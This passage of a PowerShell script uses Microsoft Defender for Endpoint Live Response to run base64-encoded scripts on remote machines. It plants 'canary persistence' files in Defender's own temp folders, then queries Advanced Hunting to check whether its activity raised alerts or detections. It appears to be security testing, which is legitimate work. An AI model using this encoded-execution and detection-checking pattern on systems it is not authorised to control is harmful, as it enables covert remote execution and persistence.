    $w = Wait-LR $ws4 $r.Response.id 120
    if ($w -and $w.status -eq 'Succeeded') { Log-Result "WS4" "SUCCESS" (Get-LROutput $ws4 $r.Response.id) }
    elseif ($w) { Log-Result "WS4" "FAILED" "Status=$($w.status)" }
    else { Log-Result "WS4" "TIMEOUT" "" }
} else { Log-Result "WS4" "SUBMIT_FAIL" $r.Error }
Start-Sleep -Seconds 10

########################################################################
# PHASE 8: CANARY PERSISTENCE
########################################################################
Write-Output "`n=== PHASE 8: CANARY ==="

$canaryB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== CANARY ==="
$ts = (Get-Date).ToString('yyyyMMdd_HHmmss')
$psoDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
$dlDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\Downloads"

"ITER8FIX_CANARY_$ts PID=$PID HOST=$env:COMPUTERNAME" | Out-File "$psoDir\iter8fix_canary.txt" -Force
"ITER8FIX_CANARY_$ts PID=$PID HOST=$env:COMPUTERNAME" | Out-File "$dlDir\iter8fix_canary.txt" -Force
Write-Output "PSO_CANARY: $(Test-Path "$psoDir\iter8fix_canary.txt")"
Write-Output "DL_CANARY: $(Test-Path "$dlDir\iter8fix_canary.txt")"

# Check old canaries
$old = @()
$old += Get-ChildItem $psoDir -Filter "*canary*" -ErrorAction SilentlyContinue
$old += Get-ChildItem $dlDir -Filter "*canary*" -ErrorAction SilentlyContinue
Write-Output "OLD_CANARIES: $($old.Count)"
foreach ($c in $old) { Write-Output "  $($c.Name) DIR=$($c.Directory.Name) MOD=$($c.LastWriteTime)" }
Write-Output "=== CANARY_DONE ==="
'@

$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($canaryB64))
$r = Submit-LR-Debug $ws2 'st3_b64exec.ps1' $b64 "iter8fix_canary"
if ($r.Success) {
    $w = Wait-LR $ws2 $r.Response.id 120
    if ($w -and $w.status -eq 'Succeeded') { Log-Result "CANARY" "SUCCESS" (Get-LROutput $ws2 $r.Response.id) }
    elseif ($w) { Log-Result "CANARY" "FAILED" "Status=$($w.status)" }
    else { Log-Result "CANARY" "TIMEOUT" "" }
} else { Log-Result "CANARY" "SUBMIT_FAIL" $r.Error }

} else {
    Write-Output "`n=== SKIPPING PHASES 2-8: Diagnostic failed, machines may be offline ==="
}

########################################################################
# PHASE 9: ADVANCED HUNTING (always works — cloud side)
########################################################################
Write-Output "`n=== PHASE 9: ADVANCED HUNTING ==="

$ahQueries = @(
    @{name='PROCS_1H'; query="DeviceProcessEvents | where Timestamp > ago(1h) | where InitiatingProcessFileName == 'SenseIR.exe' or InitiatingProcessParentFileName == 'SenseIR.exe' | summarize n=count() by DeviceName, FileName | order by n desc | take 20"},
    @{name='ALERTS_1H'; query="AlertInfo | where Timestamp > ago(1h) | join AlertEvidence on AlertId | summarize by AlertId, Title, Severity, Category | take 20"},
    @{name='DETECTION'; query="DeviceEvents | where Timestamp > ago(1h) | where ActionType has 'AntivirusDetection' or ActionType has 'ExploitGuard' | project Timestamp, DeviceName, ActionType, FileName | take 20"},
    @{name='OUR_FILES'; query="DeviceFileEvents | where Timestamp > ago(1h) | where InitiatingProcessFileName == 'powershell.exe' and InitiatingProcessParentFileName == 'SenseIR.exe' | project Timestamp, DeviceName, ActionType, FileName, FolderPath | take 20"},
    @{name='OUR_NET'; query="DeviceNetworkEvents | where Timestamp > ago(1h) | where InitiatingProcessFileName == 'powershell.exe' and InitiatingProcessParentFileName == 'SenseIR.exe' | project Timestamp, DeviceName, RemoteIP, RemotePort | take 20"}
)

foreach ($q in $ahQueries) {
    try {
        $body = @{ Query = $q.query } | ConvertTo-Json
        $result = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $headers -Method POST -Body $body -ContentType 'application/json'
        $rows = $result.Results
        $summary = "Rows=$($rows.Count)"
        if ($rows.Count -gt 0) {
            foreach ($r2 in $rows | Select-Object -First 5) {
                $summary += "`n$($r2 | ConvertTo-Json -Compress)"
            }
        }
        Log-Result "AH_$($q.name)" "SUCCESS" $summary
    } catch {
        Log-Result "AH_$($q.name)" "FAILED" $_.Exception.Message
    }
}

########################################################################
# SAVE RESULTS
########################################################################
$elapsed = ((Get-Date) - $startTime).TotalSeconds
$passed = ($results.Values | Where-Object { $_.Status -eq 'SUCCESS' }).Count
$failed = ($results.Values | Where-Object { $_.Status -in @('FAILED','TIMEOUT','SUBMIT_FAIL') }).Count
$other = ($results.Values | Where-Object { $_.Status -notin @('SUCCESS','FAILED','TIMEOUT','SUBMIT_FAIL') }).Count

Write-Output "`n=== RESULTS ==="
Write-Output "PASSED=$passed FAILED=$failed OTHER=$other TOTAL=$($results.Count) ELAPSED=$($elapsed)s"

$results | ConvertTo-Json -Depth 5 | Out-File "C:\Users\akefa\.claude\plans\iter10_iter8fix_results.txt" -Encoding UTF8
Write-Output "SAVED: iter10_iter8fix_results.txt"
Write-Output "DONE"
